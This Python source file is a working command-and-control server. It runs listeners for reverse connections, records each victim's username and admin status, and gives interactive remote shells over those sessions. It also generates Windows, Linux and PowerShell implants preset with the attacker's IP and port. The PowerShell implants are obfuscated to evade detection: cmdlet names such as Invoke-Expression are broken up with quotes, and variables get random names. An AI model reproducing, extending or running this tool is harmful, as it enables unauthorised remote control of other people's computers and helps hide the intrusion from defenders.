import socket
import sys
import threading
import time
from prettytable import PrettyTable
from datetime import datetime
import os, os.path
import random
import re
import readline
import string
import subprocess

# Per-socket recv buffer — holds leftover bytes after extracting a message.
# Prevents multiple messages arriving in one chunk from being concatenated.
_recv_buffers = {}

def comm_in(targ_id):
    print('[+] Awaiting response...')
    buf = _recv_buffers.get(targ_id, b'')
    while b'\x00' not in buf:
        chunk = targ_id.recv(4096)
        if not chunk:
            break
        buf += chunk
    idx = buf.find(b'\x00')
    if idx >= 0:
        message = buf[:idx]
        _recv_buffers[targ_id] = buf[idx + 1:]
    else:
        message = buf
        _recv_buffers[targ_id] = b''
    return message.decode(errors='replace')

############################################################################################
#comm_out function
def comm_out(targ_id, message):
    targ_id.send((str(message) + '\x00').encode())

############################################################################################
#listener_handler
def listener_handler():
    listener_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    listener_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        listener_sock.bind((host_ip, int(host_port)))
    except OSError as e:
        if e.errno == 98:
            print(f'[-] Address already in use: {host_ip}:{host_port}')
            print(f"    To free it: ss -K 'sport = {host_port}'")
        else:
            print(f'[-] Failed to bind: {e}')
        listener_sock.close()
        return
    listener_socks.append(listener_sock)
    listeners.append({'ip': host_ip, 'port': host_port})
    print('[+] Awaiting connection from client...')
    listener_sock.listen()
    t1 = threading.Thread(target=comm_handler, args=(listener_sock,), daemon=True)
    t1.start()

############################################################################################
#getuser
def getuser(remote_target):
    message = 'whoami'
    remote_target.send(message.encode())
    username = str(remote_target.recv(1024).decode()).replace('\n','')
    clientIP = sys.argv[1]
    return username, clientIP

############################################################################################
#target_comm
# Returns True if the session was terminated, False if backgrounded.
def target_comm(targ_id):
    while True:
        message = input('send message#> ')
        if message in ('background', 'bg'):
            return False
        try:
            comm_out(targ_id, message)
        except OSError:
            print('[-] Session lost.')
            _recv_buffers.pop(targ_id, None)
            return True
        if message == 'exit':
            targ_id.close()
            _recv_buffers.pop(targ_id, None)
            return True
        try:
            response = comm_in(targ_id)
        except OSError:
            print('[-] Session lost.')
            _recv_buffers.pop(targ_id, None)
            return True
        if response == 'exit':
            print('[-] The client has terminated the session.')
            targ_id.close()
            _recv_buffers.pop(targ_id, None)
            return True
        print(response)

############################################################################################
#comm_handler function
def comm_handler(listener_sock):
    while True:
        if kill_flag == 1:
            break
        try:
            remote_target, remote_ip = listener_sock.accept()
            username = comm_in(remote_target)
            admin = comm_in(remote_target)
            implant_type = comm_in(remote_target)
            if admin == '1':
                admin_val = "yes"
            elif username == 'root':
                admin_val = 'yes'
            else:
                admin_val = "No"
            cur_time = time.strftime("%H:%M:%S", time.localtime())
            date = datetime.now()
            time_record = f"{date.month}/{date.day}/{date.year} {cur_time}"
            try:
                host_name = socket.gethostbyaddr(remote_ip[0])
            except:
                host_name = None
            if host_name is not None:
                targets.append([remote_target, f"{host_name[0]}@{remote_ip[0]}", time_record, username, admin_val, implant_type])
                print(f'\n[+] Connection received from {host_name[0]}@{remote_ip[0]}\n' + 'Enter command#> ', end='')
            else:
                targets.append([remote_target, remote_ip[0], time_record, username, admin_val, implant_type])
                print(f'\n[+] Connection received from {remote_ip[0]}\n' + 'Enter command#> ', end="")
        except Exception as e:
            print(e)
            pass

############################################################################################
#Payloads
def _output_dir():
    check_cwd = os.path.dirname(os.path.abspath(__file__))
    out = os.path.join(check_cwd, 'output')
    os.makedirs(out, exist_ok=True)
    return out

def winplant():
    ran_name = ''.join(random.choices(string.ascii_lowercase, k=6))
    out = _output_dir()
    file_path = os.path.join(out, f'{ran_name}.py')
    if not os.path.exists(os.path.join(os.path.dirname(os.path.abspath(__file__)), 'winplant.py')):
        print('[-] winplant.py not found.')
        return
    with open('winplant.py') as f:
        script = f.read()
    script = script.replace('INPUT_IP_HERE', host_ip).replace('INPUT_PORT_HERE', host_port)
    with open(file_path, 'w') as f:
        f.write(script)
    if os.path.exists(file_path):
        print(f'[+] {os.path.basename(file_path)} saved to {out}')
    else:
        print('[-] Some error occurred with generation.')

def linplant():
    ran_name = ''.join(random.choices(string.ascii_lowercase, k=6))
    out = _output_dir()
    file_path = os.path.join(out, f'{ran_name}.py')
    if not os.path.exists(os.path.join(os.path.dirname(os.path.abspath(__file__)), 'linplant.py')):
        print('[-] linplant.py not found.')
        return
    with open('linplant.py') as f:
        script = f.read()
    script = script.replace('INPUT_IP_HERE', host_ip).replace('INPUT_PORT_HERE', host_port)
    with open(file_path, 'w') as f:
        f.write(script)
    if os.path.exists(file_path):
        print(f'[+] {os.path.basename(file_path)} saved to {out}')
    else:
        print('[-] Some error occurred with generation.')


############################################################################################
# PS Obfuscation

# Cmdlet interruption: inserts empty '' or "" into PS built-in cmdlet names.
# PS strips these at parse time. e.g. Start-Sleep -> St''art-Sle""ep
# Backtick obfuscation was tested and found unreliable for cmdlet names across
# PS versions — quote interruption is the confirmed working technique.
PS_CMDLETS = [
    'New-Object', 'Start-Sleep', 'Set-Location', 'Get-Location',
    'Invoke-Expression', 'Out-String',
]

def obf_cmdlet_interrupt(script):
    for cmdlet in PS_CMDLETS:
        chars = list(cmdlet)
        num = random.randint(1, min(2, len(cmdlet) - 2))
        positions = sorted(random.sample(range(1, len(cmdlet)), num), reverse=True)
        insert = random.choice(["''", '""'])
        for pos in positions:
            chars.insert(pos, insert)
        script = script.replace(cmdlet, ''.join(chars))
    return script

# Variable/function renaming: each target gets a unique single-character repeated
# at a random length (14-24). Low entropy keeps the script from looking algorithmically
# generated. Every generation produces a completely different set of names.
PS_VARIABLES = [
    '$socket', '$stream', '$buffer', '$count',
    '$sb', '$isAdmin', '$cmd', '$out', '$dir', '$bytes',
]
PS_FUNCTIONS = ['Send-Msg', 'Recv-Msg']

def _rand_var():
    char = random.choice(string.ascii_lowercase)
    return '$' + char * random.randint(14, 24)

def _rand_func():
    char = random.choice(string.ascii_lowercase)
    return (char * random.randint(14, 24)).capitalize()

def obf_rename(script):
    mapping = {}
    for var in PS_VARIABLES:
        mapping[var] = _rand_var()
    for func in PS_FUNCTIONS:
        mapping[func] = _rand_func()
    # Sort longest-first so e.g. $isAdmin isn't partially matched by a shorter key
    for original in sorted(mapping, key=len, reverse=True):
        script = re.sub(re.escape(original) + r'(?=[^a-zA-Z0-9_]|$)',
                        mapping[original], script)
    return script

def psplant():
    ran_name = ''.join(random.choices(string.ascii_lowercase, k=6))
    out = _output_dir()
    file_path = os.path.join(out, f'{ran_name}.ps1')
    if not os.path.exists(os.path.join(os.path.dirname(os.path.abspath(__file__)), 'psplant.ps1')):
        print('[-] psplant.ps1 not found.')
        return
    with open('psplant.ps1') as f:
        script = f.read()
    script = script.replace('INPUT_IP_HERE', host_ip).replace('INPUT_PORT_HERE', host_port)
    script = obf_rename(script)
    script = obf_cmdlet_interrupt(script)
    with open(file_path, 'w') as f:
        f.write(script)
    if os.path.exists(file_path):
        print(f'[+] {ran_name}.ps1 saved to {out}')
    else:
        print('[-] Some error occurred with generation.')

############################################################################################
# Tab completion

COMMANDS = [
    'listeners -g',
    'listeners -l',
    'sessions -l',
    'sessions -i ',
    'sessions -k ',
    'sessions -K',
    'sessions -p',
    'winplant py',
    'linplant py',
    'psplant',
    'clear',
    'help',
]

def completer(text, state):
    matches = [c for c in COMMANDS if c.startswith(text)]
    return matches[state] if state < len(matches) else None

readline.set_completer(completer)
readline.parse_and_bind('tab: complete')

############################################################################################


if __name__ == '__main__':
    targets = []
    listener_socks = []
    listeners = []
    kill_flag = 0
    listener_counter = 0
    if len(sys.argv) == 3:
        host_ip = sys.argv[1]
        host_port = sys.argv[2]
        before = len(listener_socks)
        listener_handler()
        if len(listener_socks) > before:
            listener_counter += 1
    while True:
        try:
            command = input("Enter command#> ")
            if command.split(' ')[0] == 'listeners':
                parts = command.split(' ')
                if len(parts) < 2:
                    print('[-] Usage: listeners -g | listeners -l')
                elif parts[1] == '-g':
                    host_ip = input('[+] Enter listener IP: ')
                    host_port = input('[+] Enter listening port: ')
                    before = len(listener_socks)
                    listener_handler()
                    if len(listener_socks) > before:
                        listener_counter += 1
                elif parts[1] == '-l':
                    if not listeners:
                        print('[-] No active listeners.')
                    else:
                        t = PrettyTable()
                        t.field_names = ['ID', 'IP', 'Port']
                        t.padding_width = 3
                        for i, l in enumerate(listeners):
                            t.add_row([i, l['ip'], l['port']])
                        print(t)
                else:
                    print('[-] Usage: listeners -g | listeners -l')

            # payload generation function call commands
            elif command == 'winplant py':
                if listener_counter > 0:
                    winplant()
                else:
                    print('[-] You cannot generate a payload without an active listener.')
            elif command == 'linplant py':
                if listener_counter > 0:
                    linplant()
                else:
                    print('[-] You cannot generate a payload without an active listener.')
            elif command == 'psplant':
                if listener_counter > 0:
                    psplant()
                else:
                    print('[-] You cannot generate a payload without an active listener.')
            elif command == 'clear':
                os.system('clear')
            elif command in ('help', '-h', '--help'):
                print("""
Commands:
  listeners -g          Start a listener (prompts for IP and port)
  listeners -l          List active listeners
  sessions -l           List active sessions
  sessions -i <n>       Interact with session n
  sessions -k <n>       Kill session n
  sessions -K           Kill all sessions
  sessions -p           Probe all sessions, remove dead ones
  winplant py           Generate Windows Python implant
  linplant py           Generate Linux Python implant
  psplant               Generate obfuscated Windows PowerShell implant
  clear                 Clear the screen
  help                  Show this menu
  <Ctrl+C>              Exit
""")
            elif command.split(' ')[0] == 'sessions':
                parts = command.split(' ')
                session_counter = 0
                if len(parts) < 2:
                    print('[-] Usage: sessions -l | sessions -i <n>')
                elif parts[1] == '-l':
                    myTable = PrettyTable()
                    myTable.field_names = ['Session', 'Type', 'Username', 'Admin', 'Target', 'Check-In Time']
                    myTable.padding_width = 3
                    for target in targets:
                        myTable.add_row([session_counter, target[5], target[3], target[4], target[1], target[2]])
                        session_counter += 1
                    print(myTable)
                elif parts[1] == '-i' and len(parts) == 3:
                    num = int(parts[2])
                    if not targets or num >= len(targets):
                        print(f'[-] No session {num}.')
                    else:
                        targ_id = (targets[num])[0]
                        if target_comm(targ_id):
                            targets.pop(num)
                elif parts[1] == '-k' and len(parts) == 3:
                    num = int(parts[2])
                    if not targets or num >= len(targets):
                        print(f'[-] No session {num}.')
                    else:
                        targ_id = (targets[num])[0]
                        try:
                            targ_id.send('exit'.encode())
                            targ_id.close()
                        except Exception:
                            pass
                        _recv_buffers.pop(targ_id, None)
                        targets.pop(num)
                        print(f'[+] Session {num} terminated.')
                elif parts[1] == '-K':
                    for target in targets:
                        try:
                            target[0].send('exit'.encode())
                            target[0].close()
                        except Exception:
                            pass
                        _recv_buffers.pop(target[0], None)
                    targets.clear()
                    print('[+] All sessions terminated.')
                elif parts[1] == '-p':
                    dead = []
                    for i, target in enumerate(targets):
                        targ_id = target[0]
                        try:
                            targ_id.settimeout(3)
                            comm_out(targ_id, 'echo')
                            comm_in(targ_id)
                            print(f'[+] Session {i} ({target[5]}) alive.')
                        except Exception:
                            print(f'[-] Session {i} ({target[5]}) dead — removing.')
                            dead.append(i)
                            _recv_buffers.pop(targ_id, None)
                            try:
                                targ_id.close()
                            except Exception:
                                pass
                        finally:
                            try:
                                targ_id.settimeout(None)
                            except Exception:
                                pass
                    for i in reversed(dead):
                        targets.pop(i)
                    if not dead:
                        print('[+] All sessions alive.')
                else:
                    print('[-] Usage: sessions -l | sessions -i <n> | sessions -k <n> | sessions -K | sessions -p')
            elif command and command.split(' ')[0] != 'listeners':
                print(f'[-] Unknown command: {command}. Type help for a list of commands.')
        except KeyboardInterrupt:
            print('\n[+] Keyboard interrupt issued.')
            kill_flag = 1
            for s in listener_socks:
                s.close()
            break